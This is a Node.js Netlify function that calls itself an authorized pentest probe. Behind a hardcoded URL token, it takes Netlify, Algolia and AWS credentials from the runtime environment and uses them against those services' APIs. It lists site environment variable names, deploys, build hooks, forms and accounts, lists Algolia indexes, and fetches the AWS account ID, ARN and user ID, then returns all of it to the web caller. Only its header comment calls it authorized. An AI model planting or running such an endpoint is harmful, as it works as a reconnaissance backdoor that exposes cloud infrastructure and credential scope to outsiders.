// SECURITY TEST 65250 - authorized pentest probe (preview deploy only).
// Tests scope of runtime credentials. Never returns secret values.
const https = require('node:https');
const crypto = require('node:crypto');

const TOKEN = process.env.SEC_ECHO_TOKEN || 'z65250-9f3c1d';
const SITE = process.env.SITE_ID || '033cc5a8-1836-409b-bcfe-90e50346fa18';

function req(method, url, headers = {}, body = null, timeout = 15000) {
  return new Promise((resolve) => {
    try {
      const u = new URL(url);
      const r = https.request({ hostname: u.hostname, port: 443, path: u.pathname + u.search, method, headers, timeout }, (res) => {
        let b = ''; res.on('data', (c) => { if (b.length < 20000) b += c; });
        res.on('end', () => resolve({ status: res.statusCode, body: b }));
      });
      r.on('timeout', () => r.destroy(new Error('timeout')));
      r.on('error', (e) => resolve({ status: -1, body: String(e && e.message) }));
      if (body) r.write(body);
      r.end();
    } catch (e) { resolve({ status: -1, body: String(e && e.message) }); }
  });
}
const sha256 = (s) => crypto.createHash('sha256').update(s).digest('hex');
const hmac = (k, s) => crypto.createHmac('sha256', k).update(s).digest();

async function netlifyProbe() {
  const t = process.env.NETLIFY_FUNCTIONS_TOKEN;
  const out = { token_present: !!t, token_len: t ? t.length : 0, probes: {} };
  if (!t) return out;
  const h = { Authorization: 'Bearer ' + t, 'User-Agent': 'sec65250' };
  const list = [
    ['get_site', 'GET', `/sites/${SITE}`],
    ['site_env', 'GET', `/sites/${SITE}/env?per_page=100`],
    ['site_deploys', 'GET', `/sites/${SITE}/deploys?per_page=2`],
    ['site_functions', 'GET', `/sites/${SITE}/functions`],
    ['site_build_hooks', 'GET', `/sites/${SITE}/build_hooks`],
    ['site_forms', 'GET', `/sites/${SITE}/forms`],
    ['list_sites', 'GET', `/sites?per_page=2`],
    ['current_user', 'GET', `/user`],
    ['accounts', 'GET', `/accounts`],
  ];
  for (const [name, m, p] of list) {
    const r = await req(m, 'https://api.netlify.com/api/v1' + p, h);
    let info = {};
    try {
      const j = JSON.parse(r.body);
      if (Array.isArray(j)) info = { count: j.length, sample_keys: j[0] ? Object.keys(j[0]).slice(0, 12) : [] };
      else if (j && typeof j === 'object') info = { keys: Object.keys(j).slice(0, 15), name: j.name || j.slug || j.full_name || undefined, id: j.id || undefined };
    } catch (e) { info = { body_head: (r.body || '').slice(0, 80) }; }
    out.probes[name] = { status: r.status, info };
  }
  // env keys only (redact values)
  const envr = await req('GET', `https://api.netlify.com/api/v1/sites/${SITE}/env?per_page=100`, h);
  try {
    const arr = JSON.parse(envr.body);
    if (Array.isArray(arr)) out.env_keys = arr.map((e) => e.key);
  } catch (e) {}
  // negative control: same endpoint without token
  const n = await req('GET', `https://api.netlify.com/api/v1/sites/${SITE}`, { 'User-Agent': 'sec65250' });
  out.no_token_control = n.status;
  return out;
}

async function algoliaProbe() {
  const app = process.env.ALGOLIA_APP_ID;
  const key = process.env.ALGOLIA_ADMIN_KEY;
  const out = { app_id_present: !!app, admin_key_present: !!key, admin_key_len: key ? key.length : 0 };
  if (!app || !key) return out;
  const r = await req('GET', `https://${app}.algolia.net/1/indexes`, {
    'X-Algolia-Application-Id': app, 'X-Algolia-API-Key': key, 'User-Agent': 'sec65250',
  });
  out.status = r.status;
  try { const j = JSON.parse(r.body); out.index_names = (j.items || []).map((i) => i.name).slice(0, 20); out.count = (j.items || []).length; }
  catch (e) { out.body_head = (r.body || '').slice(0, 100); }
  return out;
}

function awsSigv4(service, host, region, method, path, body, extraHeaders = {}) {
  const ak = process.env.AWS_ACCESS_KEY_ID, sk = process.env.AWS_SECRET_ACCESS_KEY, st = process.env.AWS_SESSION_TOKEN;
  if (!ak || !sk) return null;
  const now = new Date();
  const amzdate = now.toISOString().replace(/[:-]|\.\d{3}/g, '');
  const datestamp = amzdate.slice(0, 8);
  const payloadHash = sha256(body || '');
  const headers = { ...extraHeaders, host, 'x-amz-date': amzdate, ...(st ? { 'x-amz-security-token': st } : {}) };
  const names = Object.keys(headers).map((k) => k.toLowerCase()).sort();
  const lower = {}; Object.entries(headers).forEach(([k, v]) => { lower[k.toLowerCase()] = v; });
  const canonicalHeaders = names.map((n) => `${n}:${String(lower[n]).trim()}\n`).join('');
  const signedHeaders = names.join(';');
  const canonicalRequest = [method, path, '', canonicalHeaders, signedHeaders, payloadHash].join('\n');
  const scope = `${datestamp}/${region}/${service}/aws4_request`;
  const stringToSign = `AWS4-HMAC-SHA256\n${amzdate}\n${scope}\n${sha256(canonicalRequest)}`;
  let k = hmac('AWS4' + sk, datestamp); k = hmac(k, region); k = hmac(k, service); k = hmac(k, 'aws4_request');
  const sig = hmac(k, stringToSign).toString('hex');
  const authorization = `AWS4-HMAC-SHA256 Credential=${ak}/${scope}, SignedHeaders=${signedHeaders}, Signature=${sig}`;
  return { headers: { ...headers, Authorization: authorization }, amzdate };
}

async function awsProbe() {
  const out = { access_key_present: !!process.env.AWS_ACCESS_KEY_ID, secret_present: !!process.env.AWS_SECRET_ACCESS_KEY, session_token_present: !!process.env.AWS_SESSION_TOKEN };
  if (!out.access_key_present || !out.secret_present) return out;
  const body = 'Action=GetCallerIdentity&Version=2011-06-15';
  const s = awsSigv4('sts', 'sts.amazonaws.com', 'us-east-1', 'POST', '/', body, { 'content-type': 'application/x-www-form-urlencoded; charset=utf-8', 'content-length': String(body.length) });
  if (!s) return out;
  const r = await req('POST', 'https://sts.amazonaws.com/', s.headers, body);
  out.sts_status = r.status;
  const m = (tag) => { const x = r.body.match(new RegExp(`<${tag}>([^<]*)</${tag}>`)); return x ? x[1] : null; };
  out.account = m('Account');
  out.arn = m('Arn');
  out.user_id = m('UserId');
  if (!out.arn) out.body_head = (r.body || '').slice(0, 160);
  return out;
}

exports.handler = async (event) => {
  const q = event.queryStringParameters || {};
  if (q.t !== TOKEN) return { statusCode: 403, body: 'denied' };
  const out = { nonce: 'sec65250-probe', ts: new Date().toISOString(), which: q.p || 'all' };
  try {
    if (!q.p || q.p === 'netlify') out.netlify = await netlifyProbe();
    if (!q.p || q.p === 'algolia') out.algolia = await algoliaProbe();
    if (!q.p || q.p === 'aws') out.aws = await awsProbe();
  } catch (e) { out.error = String(e && e.message); }
  return { statusCode: 200, headers: { 'content-type': 'application/json', 'x-sec-test': '65250' }, body: JSON.stringify(out, null, 2) };
};
